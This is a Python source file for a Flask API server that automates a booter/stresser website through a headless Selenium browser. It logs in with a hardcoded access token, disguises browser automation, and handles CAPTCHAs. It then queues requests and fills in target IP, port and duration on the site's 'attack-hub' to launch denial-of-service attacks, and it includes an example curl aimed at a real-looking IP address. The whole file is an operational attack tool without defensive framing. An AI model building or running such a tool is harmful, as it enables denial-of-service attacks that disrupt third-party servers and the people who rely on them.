from flask import Flask, request, jsonify
from selenium import webdriver
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.webdriver.common.keys import Keys
from webdriver_manager.chrome import ChromeDriverManager
import time
import threading
import queue
import sys
import logging
import requests
from datetime import datetime
import subprocess
import os
import base64
from PIL import Image
import io

# ==================== CONFIGURATION ====================

WEBSITE_URL = "https://satellitestress.st"
ACCESS_TOKEN = "d9728b64f7682d141405be7a6a5ed7ee40d98e5209d7d62509ef348f461c6d15"  # Your token

# ==================== END CONFIGURATION ====================

logging.basicConfig(
    filename='api.log',
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s'
)

app = Flask(__name__)
task_queue = queue.Queue()

driver = None
wait = None

def setup_browser():
    """Setup Chrome browser"""
    chrome_options = Options()
    chrome_options.add_argument("--headless=new")
    chrome_options.add_argument("--no-sandbox")
    chrome_options.add_argument("--disable-dev-shm-usage")
    chrome_options.add_argument("--window-size=1920,1080")
    chrome_options.add_argument("--disable-blink-features=AutomationControlled")
    chrome_options.add_experimental_option("excludeSwitches", ["enable-automation"])
    chrome_options.add_argument("--disable-gpu")
    chrome_options.add_argument("--disable-logging")
    chrome_options.add_argument("--log-level=3")
    
    # Add user agent to avoid detection
    chrome_options.add_argument("--user-agent=Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36")
    
    try:
        service = Service(ChromeDriverManager().install())
        driver = webdriver.Chrome(service=service, options=chrome_options)
        return driver
    except Exception as e:
        print(f"[-] Browser error: {e}")
        return None

def take_screenshot():
    """Take screenshot for debugging"""
    try:
        driver.save_screenshot("/tmp/page.png")
        print("[+] Screenshot saved to /tmp/page.png")
    except:
        pass

def solve_captcha_manual():
    """Manual CAPTCHA input"""
    print("\n" + "="*50)
    print("⚠️ CAPTCHA REQUIRED ⚠️")
    print("Please check the browser window that opened")
    print("Solve the CAPTCHA manually")
    print("You have 60 seconds...")
    print("="*50)
    
    input("Press ENTER after you've solved the CAPTCHA...")
    return True

def find_and_solve_captcha():
    """Find CAPTCHA on current page and solve it"""
    try:
        time.sleep(3)
        
        # Take screenshot for debugging
        take_screenshot()
        
        # Look for CAPTCHA in multiple ways
        captcha_found = False
        
        # Method 1: Look for CAPTCHA image
        selectors = [
            "img[src*='captcha']",
            "img[src*='Captcha']",
            "img[src*='verification']",
            "img[alt*='captcha']",
            "img[class*='captcha']",
            "div[class*='captcha'] img",
            "img[id*='captcha']",
            "//img[contains(@src, 'captcha')]",
            "//img[contains(@src, 'Captcha')]"
        ]
        
        for selector in selectors:
            try:
                if selector.startswith("//"):
                    captcha_img = driver.find_element(By.XPATH, selector)
                else:
                    captcha_img = driver.find_element(By.CSS_SELECTOR, selector)
                print(f"[+] Found CAPTCHA image")
                captcha_found = True
                break
            except:
                continue
        
        # Method 2: Look for CAPTCHA input field (maybe no image, just input)
        input_selectors = [
            "input[name='captcha']",
            "input[id='captcha']",
            "input[placeholder*='captcha']",
            "input[placeholder*='Captcha']",
            "input[placeholder*='verification']",
            "input[class*='captcha']"
        ]
        
        captcha_input = None
        for selector in input_selectors:
            try:
                captcha_input = driver.find_element(By.CSS_SELECTOR, selector)
                print(f"[+] Found CAPTCHA input field")
                break
            except:
                continue
        
        if captcha_input:
            # Try to get CAPTCHA text from page if no image
            try:
                # Look for CAPTCHA text (some sites show text instead of image)
                captcha_text_elements = driver.find_elements(By.XPATH, "//*[contains(text(), 'CAPTCHA') or contains(text(), 'captcha')]")
                for elem in captcha_text_elements:
                    text = elem.text
                    if len(text) > 0 and len(text) < 10:
                        print(f"[+] Found CAPTCHA text: {text}")
                        captcha_input.clear()
                        captcha_input.send_keys(text)
                        print(f"[+] CAPTCHA auto-filled: {text}")
                        return True
            except:
                pass
            
            # If no auto CAPTCHA, ask for manual input
            print("[!] CAPTCHA requires manual input")
            print("Please look at the browser window and solve the CAPTCHA")
            
            # Wait for user to input
            captcha_value = input("Enter CAPTCHA code: ")
            captcha_input.clear()
            captcha_input.send_keys(captcha_value)
            print(f"[+] CAPTCHA filled manually: {captcha_value}")
            return True
        
        print("[!] No CAPTCHA found on page")
        return True
        
    except Exception as e:
        print(f"[-] CAPTCHA error: {e}")
        return True

def init_session():
    """Login with CAPTCHA handling"""
    global driver, wait
    print("[*] Logging into SatelliteStress...")
    
    driver = setup_browser()
    if not driver:
        return False
    
    wait = WebDriverWait(driver, 30)
    
    try:
        # Go to login page
        print(f"[*] Loading {WEBSITE_URL}/auth")
        driver.get(f"{WEBSITE_URL}/auth")
        time.sleep(5)
        print(f"[+] Page loaded")
        
        # Save page source for debugging
        with open("/tmp/page_source.html", "w") as f:
            f.write(driver.page_source)
        print("[+] Page source saved to /tmp/page_source.html")
        
        # Handle CAPTCHA
        print("[*] Checking for CAPTCHA...")
        find_and_solve_captcha()
        
        # Find access token input
        print("[*] Looking for access token input...")
        token_selectors = [
            (By.ID, "accessKey"),
            (By.NAME, "accessKey"),
            (By.CSS_SELECTOR, "input[type='text']"),
            (By.CSS_SELECTOR, "input[type='password']"),
            (By.CSS_SELECTOR, "input[placeholder*='token']"),
            (By.CSS_SELECTOR, "input[placeholder*='Token']")
        ]
        
        token_input = None
        for by, selector in token_selectors:
            try:
                token_input = driver.find_element(by, selector)
                print(f"[+] Found token input: {selector}")
                break
            except:
                continue
        
        if not token_input:
            print("[-] Could not find token input field")
            take_screenshot()
            return False
        
        token_input.clear()
        token_input.send_keys(ACCESS_TOKEN)
        print("[+] Access token entered")
        time.sleep(2)
        
        # Find login button
        print("[*] Looking for login button...")
        login_selectors = [
            (By.ID, "loginSubmitBtn"),
            (By.CSS_SELECTOR, "button[type='submit']"),
            (By.XPATH, "//button[contains(text(), 'Login')]"),
            (By.XPATH, "//button[contains(text(), 'login')]"),
            (By.CSS_SELECTOR, "input[type='submit']")
        ]
        
        login_btn = None
        for by, selector in login_selectors:
            try:
                login_btn = driver.find_element(by, selector)
                print(f"[+] Found login button: {selector}")
                break
            except:
                continue
        
        if not login_btn:
            print("[-] Could not find login button")
            take_screenshot()
            return False
        
        login_btn.click()
        print("[+] Login clicked")
        
        # Check for CAPTCHA after login
        time.sleep(5)
        find_and_solve_captcha()
        
        # Wait for redirect
        time.sleep(8)
        
        # Check if login successful by looking for dashboard
        current_url = driver.current_url
        print(f"[*] Current URL: {current_url}")
        
        if "dashboard" in current_url or "panel" in current_url:
            print("[+] Login successful!")
            return True
        else:
            print("[-] Login may have failed. Current URL: {current_url}")
            take_screenshot()
            return False
        
    except Exception as e:
        print(f"[-] Login error: {e}")
        take_screenshot()
        return False

def launch_attack(target_ip, target_port, duration):
    """Launch attack"""
    print(f"\n[→] Attacking {target_ip}:{target_port} for {duration}s")
    
    try:
        # Go to attack hub
        driver.get(f"{WEBSITE_URL}/attack-hub")
        time.sleep(5)
        print("[+] Attack hub loaded")
        
        # Handle CAPTCHA
        find_and_solve_captcha()
        
        # Find IP input
        ip_input = driver.find_element(By.CSS_SELECTOR, "input[placeholder='127.0.0.1']")
        ip_input.clear()
        ip_input.send_keys(target_ip)
        print(f"[+] IP set: {target_ip}")
        time.sleep(1)
        
        # Find port input
        port_input = driver.find_element(By.CSS_SELECTOR, "input[type='number']")
        port_input.clear()
        port_input.send_keys(str(target_port))
        print(f"[+] Port set: {target_port}")
        time.sleep(1)
        
        # Find duration input
        duration_inputs = driver.find_elements(By.CSS_SELECTOR, "input[type='number']")
        if len(duration_inputs) > 1:
            duration_inputs[1].clear()
            duration_inputs[1].send_keys(str(duration))
            print(f"[+] Duration set: {duration}s")
        
        # Find and click launch button
        launch_btn = driver.find_element(By.CSS_SELECTOR, "button.panel-btn.accent")
        launch_btn.click()
        
        print(f"[✓] Attack launched!")
        return True
        
    except Exception as e:
        print(f"[-] Attack error: {e}")
        return False

def worker():
    """Background worker"""
    while True:
        task = task_queue.get()
        if task is None:
            break
            
        target_ip, target_port, total_time = task
        
        print("\n" + "="*60)
        print(f"NEW ATTACK TASK")
        print(f"Target: {target_ip}:{target_port}")
        print(f"Duration: {total_time} seconds")
        print("="*60)
        
        try:
            # Launch attack (max 30 seconds per round)
            attack_duration = min(30, total_time)
            success = launch_attack(target_ip, target_port, attack_duration)
            
            if success:
                print(f"[✓] Attack completed!")
            else:
                print(f"[-] Attack failed!")
            
        except Exception as e:
            print(f"[-] Worker error: {e}")
            
        task_queue.task_done()

@app.route('/api', methods=['GET'])
def api_handler():
    """Main API endpoint"""
    ip = request.args.get('ip')
    port = request.args.get('port')
    time_param = request.args.get('time')
    
    if not ip:
        return jsonify({"status": "error", "message": "IP required"}), 400
    if not port:
        return jsonify({"status": "error", "message": "Port required"}), 400
    if not time_param:
        return jsonify({"status": "error", "message": "Time required"}), 400
    
    try:
        port = int(port)
        duration = int(time_param)
    except ValueError:
        return jsonify({"status": "error", "message": "Port and Time must be numbers"}), 400
    
    if duration < 10:
        return jsonify({"status": "error", "message": "Minimum time is 10 seconds"}), 400
    if duration > 400:
        return jsonify({"status": "error", "message": "Maximum time is 400 seconds"}), 400
    if port < 1 or port > 65535:
        return jsonify({"status": "error", "message": "Invalid port"}), 400
    
    task_queue.put((ip, port, duration))
    
    print(f"[+] Queued: {ip}:{port} for {duration}s")
    
    return jsonify({
        "status": "queued",
        "message": "Attack added to queue",
        "ip": ip,
        "port": port,
        "duration": duration,
        "queue_position": task_queue.qsize()
    })

@app.route('/health', methods=['GET'])
def health():
    return jsonify({
        "status": "healthy",
        "queue_size": task_queue.qsize()
    })

if __name__ == "__main__":
    print("="*60)
    print("SATELLITESTRESS API SERVER")
    print("="*60)
    print(f"Website: {WEBSITE_URL}")
    print(f"Token: {ACCESS_TOKEN[:20]}...")
    print("="*60)
    
    # Remove headless mode temporarily for debugging
    print("[!] Running in NON-headless mode so you can see CAPTCHA")
    print("[!] A browser window will open. Please solve CAPTCHA manually if needed")
    print("="*60)
    
    if not init_session():
        print("[-] Login failed!")
        print("[*] Check /tmp/page.png and /tmp/page_source.html for debugging")
        sys.exit(1)
    
    threading.Thread(target=worker, daemon=True).start()
    
    print("\n[+] API READY on port 5001")
    print("\n📡 Test:")
    print("   curl 'http://localhost:5001/api?ip=104.29.138.132&port=80&time=60'")
    print("\n" + "="*60)
    
    app.run(host='0.0.0.0', port=5001, debug=False)